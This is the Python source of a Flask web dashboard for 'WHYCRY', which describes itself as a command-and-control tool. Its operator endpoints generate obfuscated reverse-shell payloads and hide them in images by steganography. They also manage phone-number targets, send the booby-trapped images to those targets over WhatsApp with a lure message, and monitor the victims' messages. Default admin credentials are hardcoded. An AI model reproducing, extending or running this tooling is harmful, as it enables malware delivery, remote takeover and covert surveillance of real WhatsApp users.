#!/usr/bin/env python3
# WHYCRY Web Dashboard v5.0
# Sleek Modern Interface

from flask import Flask, render_template, request, jsonify, session, redirect, url_for, send_file
from flask_socketio import SocketIO, emit
from flask_login import LoginManager, UserMixin, login_user, logout_user, login_required, current_user
from flask_cors import CORS
import json
import os
import sys
import threading
import time
from datetime import datetime
import logging
from colorama import Fore, Style
import asyncio

# Add parent directory to path
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from core.whatsapp_c2 import EnhancedWhatsAppC2
from core.advanced_stego import QuantumSteganography, StegoAnalyzer
from core.payload_factory import PayloadFactory

app = Flask(__name__, 
           static_folder='static',
           template_folder='templates')
app.config['SECRET_KEY'] = os.urandom(32)
app.config['SESSION_TYPE'] = 'filesystem'

CORS(app)
socketio = SocketIO(app, cors_allowed_origins="*", async_mode='threading')
login_manager = LoginManager()
login_manager.init_app(app)
login_manager.login_view = 'login'

# Mock user database
users = {
    'admin': {
        'password': 'whycry_master_2024',
        'role': 'admin'
    }
}

class User(UserMixin):
    def __init__(self, id):
        self.id = id
        self.username = id

@login_manager.user_loader
def load_user(user_id):
    return User(user_id)

# Global instances
whatsapp_c2 = None
stego_engine = QuantumSteganography()
payload_factory = PayloadFactory()
active_sessions = {}
targets_db = {}
campaigns_db = {}

@app.route('/')
@login_required
def index():
    return render_template('dashboard.html', 
                         username=current_user.username,
                         version="5.0",
                         targets=len(targets_db),
                         campaigns=len(campaigns_db))

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.form.get('username')
        password = request.form.get('password')
        
        if username in users and users[username]['password'] == password:
            user = User(username)
            login_user(user)
            return redirect(url_for('index'))
        
        return render_template('login.html', error='Invalid credentials')
    
    return render_template('login.html')

@app.route('/logout')
@login_required
def logout():
    logout_user()
    return redirect(url_for('login'))

@app.route('/api/whatsapp/status')
@login_required
def whatsapp_status():
    global whatsapp_c2
    status = {
        'authenticated': whatsapp_c2.authenticated if whatsapp_c2 else False,
        'session_path': whatsapp_c2.session_path if whatsapp_c2 else None,
        'qr_code': f'/static/qr/{os.path.basename(whatsapp_c2.qr_code_path)}' 
                  if whatsapp_c2 and os.path.exists(whatsapp_c2.qr_code_path) else None
    }
    return jsonify(status)

@app.route('/api/whatsapp/authenticate', methods=['POST'])
@login_required
def whatsapp_authenticate():
    global whatsapp_c2
    
    if not whatsapp_c2:
        whatsapp_c2 = EnhancedWhatsAppC2()
        whatsapp_c2.create_stealth_driver()
    
    # Run authentication in background
    def auth_task():
        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            result = loop.run_until_complete(whatsapp_c2.authenticate())
            socketio.emit('auth_result', {'success': result})
            loop.close()
        except Exception as e:
            socketio.emit('auth_error', {'error': str(e)})
    
    thread = threading.Thread(target=auth_task)
    thread.daemon = True
    thread.start()
    
    return jsonify({'status': 'authentication_started'})

@app.route('/api/targets', methods=['GET', 'POST', 'DELETE'])
@login_required
def manage_targets():
    if request.method == 'GET':
        return jsonify(list(targets_db.values()))
    
    elif request.method == 'POST':
        target = request.json
        target_id = target.get('phone')
        targets_db[target_id] = {
            **target,
            'id': target_id,
            'created': datetime.now().isoformat(),
            'status': 'pending'
        }
        socketio.emit('target_added', targets_db[target_id])
        return jsonify({'success': True})
    
    elif request.method == 'DELETE':
        target_id = request.args.get('id')
        if target_id in targets_db:
            del targets_db[target_id]
            return jsonify({'success': True})
        return jsonify({'success': False, 'error': 'Target not found'})

@app.route('/api/payload/generate', methods=['POST'])
@login_required
def generate_payload():
    data = request.json
    
    try:
        platform = data.get('platform', 'windows')
        payload_type = data.get('type', 'reverse_shell')
        lhost = data.get('lhost', '127.0.0.1')
        lport = data.get('lport', 4444)
        
        payload = payload_factory.generate_payload(
            platform_type=platform,
            payload_type=payload_type,
            lhost=lhost,
            lport=lport,
            obfuscate=True
        )
        
        # Save payload
        payload_dir = 'storage/payloads'
        os.makedirs(payload_dir, exist_ok=True)
        payload_filename = f"payload_{platform}_{int(time.time())}.bin"
        payload_path = os.path.join(payload_dir, payload_filename)
        
        with open(payload_path, 'wb') as f:
            if isinstance(payload, str):
                f.write(payload.encode())
            else:
                f.write(payload)
        
        return jsonify({
            'success': True,
            'payload_path': payload_path,
            'size': os.path.getsize(payload_path),
            'platform': platform
        })
        
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/stego/embed', methods=['POST'])
@login_required
def embed_payload():
    try:
        image_file = request.files['image']
        payload_file = request.files['payload']
        
        # Save uploaded files
        image_path = f"storage/uploads/{image_file.filename}"
        payload_path = f"storage/uploads/{payload_file.filename}"
        
        os.makedirs('storage/uploads', exist_ok=True)
        image_file.save(image_path)
        payload_file.save(payload_path)
        
        # Read payload
        with open(payload_path, 'rb') as f:
            payload_data = f.read()
        
        # Embed payload
        output_path, metadata = stego_engine.embed_payload(
            image_path, 
            payload_data,
            f"storage/stego/stego_{int(time.time())}.jpg"
        )
        
        os.makedirs('storage/stego', exist_ok=True)
        
        # Analyze stego image
        analysis = StegoAnalyzer.analyze(output_path)
        
        return jsonify({
            'success': True,
            'stego_path': output_path,
            'metadata': metadata,
            'analysis': analysis
        })
        
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/campaign/launch', methods=['POST'])
@login_required
def launch_campaign():
    data = request.json
    
    try:
        target_ids = data.get('targets', [])
        stego_path = data.get('stego_path')
        message = data.get('message', 'Check this out!')
        
        campaign_id = f"campaign_{int(time.time())}"
        
        def campaign_task():
            global whatsapp_c2
            
            if not whatsapp_c2 or not whatsapp_c2.authenticated:
                socketio.emit('campaign_error', {
                    'campaign_id': campaign_id,
                    'error': 'WhatsApp not authenticated'
                })
                return
            
            results = []
            for target_id in target_ids:
                try:
                    loop = asyncio.new_event_loop()
                    asyncio.set_event_loop(loop)
                    
                    success = loop.run_until_complete(
                        whatsapp_c2.send_message(
                            target_id,
                            message,
                            is_image=True,
                            image_path=stego_path
                        )
                    )
                    
                    loop.close()
                    
                    results.append({
                        'target': target_id,
                        'success': success,
                        'timestamp': datetime.now().isoformat()
                    })
                    
                    socketio.emit('campaign_progress', {
                        'campaign_id': campaign_id,
                        'target': target_id,
                        'success': success
                    })
                    
                except Exception as e:
                    results.append({
                        'target': target_id,
                        'success': False,
                        'error': str(e)
                    })
            
            # Save campaign results
            campaigns_db[campaign_id] = {
                'id': campaign_id,
                'targets': target_ids,
                'stego_path': stego_path,
                'results': results,
                'timestamp': datetime.now().isoformat()
            }
            
            socketio.emit('campaign_complete', {
                'campaign_id': campaign_id,
                'results': results
            })
        
        thread = threading.Thread(target=campaign_task)
        thread.daemon = True
        thread.start()
        
        return jsonify({
            'success': True,
            'campaign_id': campaign_id,
            'message': 'Campaign launched in background'
        })
        
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

@app.route('/api/monitor/start', methods=['POST'])
@login_required
def start_monitoring():
    global whatsapp_c2
    
    if not whatsapp_c2 or not whatsapp_c2.authenticated:
        return jsonify({'success': False, 'error': 'WhatsApp not authenticated'})
    
    def monitor_task():
        async def message_callback(message):
            socketio.emit('new_message', {
                'sender': message.get('sender'),
                'text': message.get('text'),
                'timestamp': message.get('timestamp')
            })
        
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        loop.run_until_complete(whatsapp_c2.monitor_messages(message_callback))
    
    thread = threading.Thread(target=monitor_task)
    thread.daemon = True
    thread.start()
    
    return jsonify({'success': True, 'message': 'Monitoring started'})

@app.route('/api/system/stats')
@login_required
def system_stats():
    import psutil
    
    stats = {
        'cpu_percent': psutil.cpu_percent(),
        'memory_percent': psutil.virtual_memory().percent,
        'disk_usage': psutil.disk_usage('/').percent,
        'active_threads': threading.active_count(),
        'platform': sys.platform,
        'python_version': sys.version
    }
    
    return jsonify(stats)

@socketio.on('connect')
def handle_connect():
    print(f"[+] Client connected: {request.sid}")
    emit('connected', {'message': 'Connected to WHYCRY C2'})

@socketio.on('disconnect')
def handle_disconnect():
    print(f"[-] Client disconnected: {request.sid}")

# CLI endpoints for hybrid operation
@app.route('/api/cli/command', methods=['POST'])
@login_required
def cli_command():
    data = request.json
    command = data.get('command', '')
    
    # Parse and execute CLI commands
    result = execute_cli_command(command)
    
    return jsonify(result)

def execute_cli_command(command):
    """Execute CLI commands from web interface"""
    parts = command.split()
    if not parts:
        return {'output': '', 'error': 'No command provided'}
    
    cmd = parts[0].lower()
    args = parts[1:] if len(parts) > 1 else []
    
    output_lines = []
    
    if cmd == 'help':
        output_lines = [
            "WHYCRY CLI Commands:",
            "  help                    - Show this help",
            "  status                  - Show system status",
            "  targets list            - List all targets",
            "  targets add <phone>     - Add new target",
            "  payload gen <platform>  - Generate payload",
            "  stego embed <img> <pl>  - Create stego image",
            "  send <target> <stego>   - Send stego to target",
            "  monitor start           - Start message monitoring",
            "  sessions                - List active sessions"
        ]
    
    elif cmd == 'status':
        output_lines = [
            f"WHYCRY Status:",
            f"  Version: 5.0",
            f"  WhatsApp: {'Authenticated' if whatsapp_c2 and whatsapp_c2.authenticated else 'Not authenticated'}",
            f"  Targets: {len(targets_db)}",
            f"  Campaigns: {len(campaigns_db)}",
            f"  Platform: {sys.platform}"
        ]
    
    elif cmd == 'targets':
        if len(args) > 0 and args[0] == 'list':
            if targets_db:
                output_lines.append("Targets:")
                for target_id, target in targets_db.items():
                    output_lines.append(f"  {target_id}: {target.get('name', 'Unknown')} ({target.get('status')})")
            else:
                output_lines.append("No targets configured")
        
        elif len(args) > 1 and args[0] == 'add':
            phone = args[1]
            targets_db[phone] = {
                'phone': phone,
                'name': args[2] if len(args) > 2 else 'Unknown',
                'status': 'pending'
            }
            output_lines.append(f"Target added: {phone}")
    
    elif cmd == 'sessions':
        output_lines = ["Active Sessions:"]
        for sid, session in active_sessions.items():
            output_lines.append(f"  {sid}: {session}")
    
    else:
        output_lines = [f"Unknown command: {cmd}. Type 'help' for available commands."]
    
    return {
        'output': '\\n'.join(output_lines),
        'error': ''
    }

if __name__ == '__main__':
    # Create necessary directories
    os.makedirs('static/qr', exist_ok=True)
    os.makedirs('storage/uploads', exist_ok=True)
    os.makedirs('storage/stego', exist_ok=True)
    os.makedirs('storage/payloads', exist_ok=True)
    os.makedirs('logs', exist_ok=True)
    
    print(Fore.CYAN + """
╔════════════════════════════════════════════════════════════╗
║   WHYCRY Web Dashboard v5.0 - BeduSec Advanced C2         ║
║                                                            ║
║   Web Interface: http://127.0.0.1:5000                    ║
║   Default Credentials: admin / whycry_master_2024         ║
║                                                            ║
║   Starting server...                                      ║
╚════════════════════════════════════════════════════════════╝
    """ + Style.RESET_ALL)
    
    socketio.run(app, 
                host='0.0.0.0', 
                port=5000, 
                debug=False, 
                allow_unsafe_werkzeug=True,
                keyfile='ssl/key.pem' if os.path.exists('ssl/key.pem') else None,
                certfile='ssl/cert.pem' if os.path.exists('ssl/cert.pem') else None)
